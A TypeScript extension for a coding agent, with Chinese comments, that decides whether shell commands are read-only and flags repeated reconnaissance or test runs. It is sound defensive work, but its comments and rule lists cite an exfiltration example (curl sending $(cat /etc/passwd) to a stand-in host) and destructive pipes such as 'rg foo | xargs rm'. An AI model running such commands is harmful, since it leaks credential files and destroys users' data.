import type { ExtensionAPI, ToolResultEventResult } from "@earendil-works/pi-coding-agent";

/**
 * 同一轮里重复执行“只看现场”和“重新验证”是两笔高成本浪费：
 * - 同一份 git/rg/ls 结果在没有文件变化时不会因为再跑一次而变；
 * - 同一个测试命令在代码没有变化时原样重跑，只会重复同一个成功或失败。
 *
 * 这里只拦截完全相同的命令。命令不同、文件已修改、或进入下一轮用户任务后都照常允许。
 */

/**
 * 只读侦察白名单（2026-12-09 重写）。
 *
 * 旧实现是一条「只锚开头」的正则：`^ls(?:\s|$)` 命中就算只读，于是
 * `ls | rm -f x`、`echo x | tee out.txt`、`rg foo | xargs rm` 全被当成只读放行，
 * `parallel_probe` 的只读预设因此能真的删文件（评审实测）。现在改成按词判：
 *
 * 1. 按 `; && || | 换行` 切段（引号内的 `|` 不算）：管道右侧也是一条命令，必须各自过白名单；
 * 2. 每段切词、剥掉 `VAR=1` 前缀，命令名必须在 {@link READ_ONLY_COMMANDS} 里；
 * 3. `git` 的子命令单独判：先跳过全局选项取值（`-C <dir>`、`-c <k=v>`），
 *    再按子命令判写标志（`branch -D`、`remote add`、`tag -d`、`stash drop`、`config <k> <v>`…）；
 * 4. 每个命令还要过 {@link writeShapeRisk}：重定向、curl 写盘、`sed -i`、`find -delete`、命令替换。
 *
 * 只盯常见写法，不做对抗（`eval` 之类漏了也没关系：那不是这条白名单要解决的问题）。
 */
const READ_ONLY_COMMANDS = new Set([
  "rg", "grep", "find", "ls", "cat", "sed", "head", "tail", "wc", "stat",
  "ps", "ss", "netstat", "jq", "which", "command", "echo", "date", "pwd",
  "printenv", "id", "uname", "df", "du", "free", "nproc", "file", "type",
  "tree", "readlink", "realpath", "code-locate",
  // 2026-12-08：`curl` 只为**取**的那一半收进来——健康检查、读本地 API、看响应头都要用它。
  // 写盘/上传的形状由 {@link writeShapeRisk} 单独拒。
  "curl",
]);

/**
 * 会把「打印」变成「写盘」的选项，按命令列。
 *
 * 不能把 `-o` 一刀切：`rg -o` / `grep -o` 是「只打印匹配」，反而是只读；只有 `tree -o` 是写文件。
 */
const OUTPUT_WRITE_FLAGS: Record<string, RegExp> = {
  tree: /^(-o|--output)(=|$)/,
  file: /^(-o|--output)(=|$)/,
};

const FIND_MUTATIONS = ["-delete", "-exec", "-execdir", "-ok", "-okdir", "-fprint", "-fprintf", "-fls"];

/** `git -C <dir>` / `git -c <k=v>` 这类全局选项要吃一个值，不能当成子命令。 */
const GIT_GLOBAL_VALUE_OPTIONS = new Set([
  "-C", "-c", "--git-dir", "--work-tree", "--namespace", "--exec-path", "--config-env", "--super-prefix",
]);

/** 只读 git 子命令；`branch`/`remote`/`tag`/`stash`/`worktree`/`config` 同时也是写命令，写形状见 {@link gitWriteRisk}。 */
const GIT_READ_SUBCOMMANDS = new Set([
  "status", "diff", "diff-tree", "diff-index", "diff-files", "log", "show", "show-ref",
  "whatchanged", "branch", "rev-parse", "rev-list", "ls-files", "ls-tree", "cat-file",
  "grep", "blame", "remote", "describe", "check-ignore", "config", "tag", "stash",
  "worktree", "for-each-ref", "shortlog", "name-rev", "merge-base", "count-objects",
  "reflog", "ls-remote", "cherry", "symbolic-ref", "var", "help", "version", "fsck",
]);

/** 取值的只读选项：数 positional 时要把它们的值跳过，否则 `--contains HEAD` 会被当成新分支名。 */
const GIT_VALUE_FLAGS = new Set([
  "--contains", "--merged", "--no-merged", "--points-at", "--sort", "--format",
  "-n", "--max-count", "--since", "--until", "--author", "--committer", "--grep",
  "-S", "-G", "--diff-filter", "-L", "--glob", "--exclude", "--pretty", "--date",
  "--path", "--relative", "--max-age", "--min-age",
]);

/** curl 里会写盘/上传/读任意配置的选项（含紧贴取值的写法 `-oout.json`）。 */
const CURL_WRITE_FLAGS: Array<[RegExp, string]> = [
  [/^(-K|--config)(=|$)/, "curl -K/--config 会读任意配置"],
  [/^(-o|--output|--output-dir)(=|$)/, "curl -o/--output 会写盘或上传"],
  [/^(-O|--remote-name)(=|$)/, "curl -O 会写盘或上传"],
  [/^(-T|--upload-file)(=|$)/, "curl -T 会写盘或上传"],
  [/^(-F|--form)(=|$)/, "curl -F 会写盘或上传"],
  [/^(-c|--cookie-jar)(=|$)/, "curl -c/--cookie-jar 会写 cookie 文件"],
  [/^(-D|--dump-header)(=|$)/, "curl -D/--dump-header 会写盘"],
  [/^(--trace|--trace-ascii|--trace-config|--trace-time)(=|$)/, "curl --trace* 会写盘"],
  [/^--stderr(=|$)/, "curl --stderr 会写盘"],
  [/^--libcurl(=|$)/, "curl --libcurl 会写代码文件"],
  [/^(--etag-save|--hsts|--alt-svc)(=|$)/, "curl 会写缓存文件"],
];

const VERIFICATION_SEGMENT = /^(?:(?:npm|pnpm|yarn|bun)\s+(?:run\s+)?(?:test|tests|typecheck|build|check|lint)|npx\s+(?:vitest|jest|pytest|tsc|playwright\s+test)|vitest|jest|pytest|mocha|tsc|go\s+test|cargo\s+test|cargo\s+check|make\s+(?:test|check)|python(?:3)?\s+-m\s+pytest|dotnet\s+test|mvn\s+test|gradlew?(?:\s|$)|node\s+\S*(?:check|test|verify)\S*|python(?:3)?\s+\S*(?:check|test|verify)\S*)(?:\s|$)/i;

/** 首词的路径前缀（`/usr/bin/curl`）在判形状前剥掉。 */
function commandName(segment: string): string {
  const first = segment.trim().split(/\s+/)[0] ?? "";
  return first.split("/").pop()?.toLowerCase() ?? "";
}

/**
 * 段内切词：双引号/单引号包起来的整体算一个词（引号本身剥掉，和 argv 一致）。
 *
 * 切词而不是拿整段跑正则，是为了「命令位」可判：`ls -la /tmp` 里只有 `ls` 是命令名，
 * 后面跟什么参数由各命令自己的规则决定。
 */
function tokenizeSegment(segment: string): string[] {
  const tokens: string[] = [];
  let current = "";
  let quote: string | undefined;
  for (const char of segment) {
    if (quote) {
      if (char === quote) quote = undefined;
      else current += char;
      continue;
    }
    if (char === "\"" || char === "'") {
      quote = char;
      continue;
    }
    if (/\s/.test(char)) {
      if (current) {
        tokens.push(current);
        current = "";
      }
      continue;
    }
    current += char;
  }
  if (current) tokens.push(current);
  return tokens;
}

/** 剥掉 `VAR=1` 前缀（`GIT_PAGER=cat git log` 也是只读）。 */
function withoutEnvPrefix(words: string[]): string[] {
  let index = 0;
  while (index < words.length && /^[A-Za-z_][A-Za-z0-9_]*=/.test(words[index]!)) index += 1;
  return index ? words.slice(index) : words;
}

/**
 * 重定向写盘（`curl … > out.json`、`rg … 2> err.txt`）。
 *
 * `2>&1` 与 `/dev/null` 不算写盘（它们最常见的用途恰好是不留痕迹）。
 */
function redirectWriteRisk(segment: string): string | undefined {
  const unquoted = segment.replace(/"[^"]*"|'[^']*'/g, '""');
  for (const match of unquoted.matchAll(/>>?\s*([^\s|;&]+)/g)) {
    const target = match[1] ?? "";
    if (target.startsWith("&") || target.startsWith("/dev/null")) continue;
    return `重定向会写盘：${target}`;
  }
  return undefined;
}

/** `curl` 的写形状：写盘/上传/带请求体/非 GET 方法/命令替换外带数据。 */
function curlWriteRisk(args: string[]): string | undefined {
  for (let i = 0; i < args.length; i += 1) {
    const word = args[i]!;
    for (const [pattern, message] of CURL_WRITE_FLAGS) {
      if (pattern.test(word)) return message;
    }
    if (/^(-d|--data|--data-raw|--data-binary|--data-urlencode|--json)(=|$)/.test(word) || /^-d./.test(word)) {
      return "curl 只允许 GET/HEAD，带请求体的都是写操作";
    }
    const attached = /^-X(\w+)$/i.exec(word)?.[1];
    const method = attached ?? (/^(-X|--request)$/i.test(word) ? (args[i + 1] ?? "") : undefined);
    if (method && !/^(get|head)$/i.test(method)) return `curl 只允许 GET/HEAD，收到 -X ${method}`;
  }
  return undefined;
}

/** 数 `git` 子命令之后的 positional（跳过取值选项与其值）。 */
function gitPositionals(rest: string[]): string[] {
  const positionals: string[] = [];
  for (let i = 0; i < rest.length; i += 1) {
    const arg = rest[i]!;
    if (arg === "--") {
      positionals.push(...rest.slice(i + 1));
      break;
    }
    if (arg.startsWith("-")) {
      if (GIT_VALUE_FLAGS.has(arg)) i += 1;
      continue;
    }
    positionals.push(arg);
  }
  return positionals;
}

/**
 * 命中只读白名单的 git 子命令里，仍然存在的写形状。
 *
 * 旧实现只看「第一个非 `-` 开头的参数」，因此 `git branch -D main`、`git remote add …`、
 * `git tag -d v1` 全被当成只读放行（评审实测）。
 */
function gitWriteRisk(sub: string, rest: string[]): string | undefined {
  const flags = rest.filter((arg) => arg.startsWith("-"));
  const positionals = gitPositionals(rest);
  const flagged = (...names: string[]) => flags.some((flag) => names.some((name) => flag === name || flag.startsWith(`${name}=`)));
  switch (sub) {
    case "branch":
      if (flagged("-d", "-D", "--delete", "-m", "-M", "--move", "-c", "-C", "--copy", "-f", "--force", "-u", "--set-upstream-to", "--unset-upstream", "-t", "--track", "--no-track", "--edit-description", "--create-reflog")) {
        return "git branch 的写操作标志（-d/-D/-m/-c/-u/--set-upstream-to…）";
      }
      // `git branch -l 'v1*'` 的 positional 是筛选模式。
      if (positionals.length && !flagged("-l", "-a", "--all", "-r", "--remotes", "-v", "-vv", "--verbose", "--contains", "--merged", "--no-merged", "--points-at")) {
        return `git branch ${positionals[0]} 会创建分支`;
      }
      return undefined;
    case "remote": {
      const action = positionals[0];
      if (action === undefined || action === "show" || action === "get-url") return undefined;
      return `git remote ${action} 会改远端配置`;
    }
    case "tag":
      if (flagged("-d", "-D", "--delete", "-a", "--annotate", "-f", "--force", "-m", "-s", "--sign", "-u", "--local-user", "-F", "--file", "-e", "--edit")) {
        return "git tag 的写操作标志（-d/-a/-f/-m…）";
      }
      // `git tag -l 'v1*'` 的 positional 是筛选模式，不是别名。
      if (flagged("-l", "--list")) return undefined;
      // `git tag v1.0` 也会创建标签。
      if (positionals.length) return `git tag ${positionals[0]} 会创建标签`;
      return undefined;
    case "stash": {
      const action = positionals[0] ?? "list";
      return action === "list" || action === "show" ? undefined : `git stash ${action} 会改工作树或引用`;
    }
    case "worktree": {
      const action = positionals[0];
      return action === undefined || action === "list" ? undefined : `git worktree ${action} 会改工作树`;
    }
    case "reflog": {
      const action = positionals[0];
      return action === undefined || action === "show" ? undefined : `git reflog ${action} 会改引用日志`;
    }
    case "config": {
      if (flagged("--unset", "--unset-all", "--add", "--replace-all", "--rename-section", "--remove-section", "-e", "--edit")) {
        return "git config 的写操作标志（--unset/--add/--replace-all…）";
      }
      if (flagged("--get", "--get-all", "--get-regexp", "--list", "-l")) return undefined;
      // `git config <键>` 是读，`git config <键> <值>` 是写。
      return positionals.length >= 2 ? `git config ${positionals[0]} <值> 会写入配置` : undefined;
    }
    case "symbolic-ref":
      return positionals.length >= 2 ? "git symbolic-ref <引用> <目标> 会改引用" : undefined;
    default:
      return undefined;
  }
}

/** `git` 命令是否只读：先跳到子命令（跳过 `-C <dir>` 这类取值选项），再判子命令自己的写形状。 */
function gitError(args: string[]): string | undefined {
  let index = 0;
  while (index < args.length && args[index]!.startsWith("-")) {
    const arg = args[index]!;
    if (arg === "--") {
      index += 1;
      break;
    }
    index += 1;
    if (GIT_GLOBAL_VALUE_OPTIONS.has(arg) && index < args.length) index += 1;
  }
  const sub = args[index];
  // 没有子命令（`git --version`、`git -C /x`）不会改盘。
  if (sub === undefined) return undefined;
  if (!GIT_READ_SUBCOMMANDS.has(sub)) return `git 只允许只读子命令，收到：${sub}`;
  return gitWriteRisk(sub, args.slice(index + 1));
}

/** 一条命令（命令名 + 参数）的写形状：重定向以外的都看参数。 */
function writeShapeRisk(name: string, args: string[]): string | undefined {
  for (const arg of args) {
    // `curl "http://x/?a=$(cat /etc/passwd)"`：命令替换会把只读变成外带数据。
    if (/(\$\(|`)/.test(arg.replace(/\\\$/g, ""))) {
      return "命令替换（`$(…)` / 反引号）会让只读判定失真";
    }
  }
  if (name === "curl") return curlWriteRisk(args);
  if (name === "git" && args.some((arg) => /^--output(=|$)/.test(arg))) return "git --output 会写盘";
  if (name === "sed" && args.some((arg) => arg === "-i" || arg.startsWith("-i") || arg === "--in-place" || arg.startsWith("--in-place="))) {
    return "sed 不允许原地修改";
  }
  if (name === "find" && args.some((arg) => FIND_MUTATIONS.some((mutation) => arg === mutation || arg.startsWith(`${mutation}=`)))) {
    return "find 不允许执行删除或外部命令";
  }
  const outputFlag = OUTPUT_WRITE_FLAGS[name];
  if (outputFlag) {
    const flag = args.find((arg) => outputFlag.test(arg) || /^-[oO]./.test(arg));
    if (flag) return `${name} ${flag} 会写盘`;
  }
  return undefined;
}

/**
 * 一条命令是否只读；返回 `undefined` 表示放行，否则是拒绝原因。
 *
 * `parallel_probe` 的只读预设与重复提示都靠它——以前两者各写一份判定，于是 `bash -lc` 的
 * 嵌套文本只过正则、直接 argv 只过白名单，`|` 两边都漏。
 */
export function readOnlyCommandError(command: string, args: string[]): string | undefined {
  const name = commandName(command);
  const shape = writeShapeRisk(name, args);
  if (shape) return shape;
  if (name === "git") return gitError(args);
  if (name === "command") {
    return ["-v", "-V", "--show"].includes(args[0] ?? "") ? undefined : "只读白名单里 command 只允许 -v/-V";
  }
  if (!READ_ONLY_COMMANDS.has(name)) return `不在只读白名单：${name || "(空)"}`;
  if (name === "sed") {
    const quiet = args.some((arg) => arg === "-n" || arg === "--quiet" || arg === "--silent" || arg.startsWith("-n"));
    return quiet ? undefined : "sed 只允许 -n/--quiet 打印";
  }
  return undefined;
}

/** 段内是否藏着「写盘 / 往外送」的形状（兼容旧调用方：只判写形状）。 */
export function segmentWriteRisk(segment: string): string | undefined {
  const redirect = redirectWriteRisk(segment);
  if (redirect) return redirect;
  const words = withoutEnvPrefix(tokenizeSegment(segment));
  if (!words.length) return undefined;
  return writeShapeRisk(commandName(words[0]!), words.slice(1));
}

export function normalizedCommand(command: string): string {
  return command.replace(/\s+/g, " ").trim();
}

/**
 * 按 `; && || |` 与换行切段，引号内不切。
 *
 * 旧实现不切 `|`，于是命令位判定永远看不到管道右半——这正是「只读模式能删文件」的根因之一。
 */
function segments(command: string): string[] {
  const text = normalizedCommand(command);
  const parts: string[] = [];
  let current = "";
  let quote: string | undefined;
  for (let index = 0; index < text.length; index += 1) {
    const char = text[index]!;
    if (quote) {
      current += char;
      if (char === quote) quote = undefined;
      continue;
    }
    if (char === "\"" || char === "'" || char === "`") {
      quote = char;
      current += char;
      continue;
    }
    if ((char === "&" && text[index + 1] === "&") || (char === "|" && text[index + 1] === "|")) {
      parts.push(current);
      current = "";
      index += 1;
      continue;
    }
    if (char === ";" || char === "\n" || char === "|") {
      parts.push(current);
      current = "";
      continue;
    }
    current += char;
  }
  parts.push(current);
  return parts
    .map((segment) => segment.trim())
    .filter((segment) => segment && !/^cd(?:\s|$)/i.test(segment));
}

function unquoteSegment(segment: string): string {
  const trimmed = segment.trim();
  if ((trimmed.startsWith("\"") && trimmed.endsWith("\"")) || (trimmed.startsWith("'") && trimmed.endsWith("'"))) {
    return trimmed.slice(1, -1).trim();
  }
  return trimmed;
}

/**
 * 一整段 shell 文本是否只读；返回 `undefined` 表示放行，否则是拒绝原因。
 *
 * `parallel_probe` 拿它给拒绝原因（模型看到的是「哪条命令不行」而不是一个 false）。
 */
export function readOnlyScriptError(command: string): string | undefined {
  const parts = segments(command);
  if (!parts.length) return "命令为空";
  for (const part of parts) {
    const segment = unquoteSegment(part);
    const redirect = redirectWriteRisk(segment);
    if (redirect) return redirect;
    const words = withoutEnvPrefix(tokenizeSegment(segment));
    if (!words.length) continue;
    const error = readOnlyCommandError(words[0]!, words.slice(1));
    if (error) return `${error}（段：${segment.slice(0, 60)}）`;
  }
  return undefined;
}

/** 是否为完整的只读侦察命令；只要有一段可能写盘就返回 false。 */
export function isReadOnlyRecon(command: string): boolean {
  return readOnlyScriptError(command) === undefined;
}

/** 是否为测试、类型检查、构建或项目自定义 check/test/verify 脚本。 */
export function isVerificationCommand(command: string): boolean {
  const parts = segments(command);
  if (!parts.length) return false;
  return parts.some((part) => VERIFICATION_SEGMENT.test(unquoteSegment(part)));
}

export function repeatGuardKey(command: string): string {
  return normalizedCommand(command);
}

interface VerificationRecord {
  key: string;
  failed: boolean;
}

/**
 * 重复侦察/重复验证：**只提醒，不拦**（2026-12-07 用户要求给智能体自由）。
 *
 * 拦截的问题在于「模型可能确实有新理由重跑一次」，被判死之后只能绕路或硬解释。这里改成：
 * 发现同一条命令在没有改动的情况下又跑一遍，就在它这次的结果后面补一句「这条刚才跑过，结果一样」——
 * 信息仍然到眼前，但要不要继续由模型决定。
 */
export function createToolRepeatGuardExtension(): (pi: ExtensionAPI) => void {
  return (pi: ExtensionAPI): void => {
    let dirtySinceVerification = false;
    let lastVerification: VerificationRecord | undefined;
    let seenRecon = new Set<string>();
    /** 本次 tool_call 被判定为重复 → 在对应结果后补一句提示。 */
    let pendingHint = new Map<string, string>();

    pi.on("before_agent_start", (event) => {
      seenRecon = new Set<string>();
      pendingHint = new Map();
      const prompt = event.messageType === "user" ? event.prompt : "";
      if (/(重新|再跑|重跑|再测|重新测|重新验证|refresh|rerun)/i.test(prompt)) {
        dirtySinceVerification = false;
        lastVerification = undefined;
      }
    });

    pi.on("tool_call", (event) => {
      if (event.parentToolCallId || (event.toolName !== "bash" && event.toolName !== "powershell")) return undefined;
      const input = event.input as { command?: unknown };
      if (typeof input.command !== "string" || !input.command.trim()) return undefined;
      const command = input.command;
      const key = repeatGuardKey(command);
      if (isVerificationCommand(command) && !dirtySinceVerification && lastVerification?.key === key) {
        pendingHint.set(event.toolCallId, `提示（不拦）：这条验证刚才已经跑过且${lastVerification.failed ? "失败" : "通过"}，此后没有文件修改——结果大概率一样，除非确实需要复现。`);
        return undefined;
      }
      if (isReadOnlyRecon(command) && seenRecon.has(key)) {
        pendingHint.set(event.toolCallId, "提示（不拦）：这条侦察命令刚才跑过，此后没有文件修改，结果大概率一样。");
      }
      return undefined;
    });

    pi.on("tool_result", (event): ToolResultEventResult | undefined => {
      if (event.parentToolCallId) return undefined;
      const hint = pendingHint.get(event.toolCallId);
      if (hint) {
        pendingHint.delete(event.toolCallId);
        if ((event.toolName === "bash" || event.toolName === "powershell")) {
          return {
            content: [...event.content, { type: "text" as const, text: hint }],
            ...(event.structuredContent !== undefined ? { structuredContent: event.structuredContent } : {}),
          };
        }
      }
      if ((event.toolName === "edit" || event.toolName === "write") && !event.isError) {
        dirtySinceVerification = true;
        seenRecon.clear();
        return undefined;
      }
      if (event.toolName !== "bash" && event.toolName !== "powershell") return undefined;
      const input = event.input as { command?: unknown };
      if (typeof input.command !== "string" || !input.command.trim()) return undefined;
      const command = input.command;
      if (isVerificationCommand(command)) {
        lastVerification = { key: repeatGuardKey(command), failed: event.isError };
        dirtySinceVerification = false;
        return undefined;
      }
      if (isReadOnlyRecon(command)) {
        seenRecon.add(repeatGuardKey(command));
        return undefined;
      }
      // 不能可靠解析的 shell 命令按“可能修改”处理：宁可多允许一次真实重跑，也不误判。
      dirtySinceVerification = true;
      seenRecon.clear();
      return undefined;
    });
  };
}
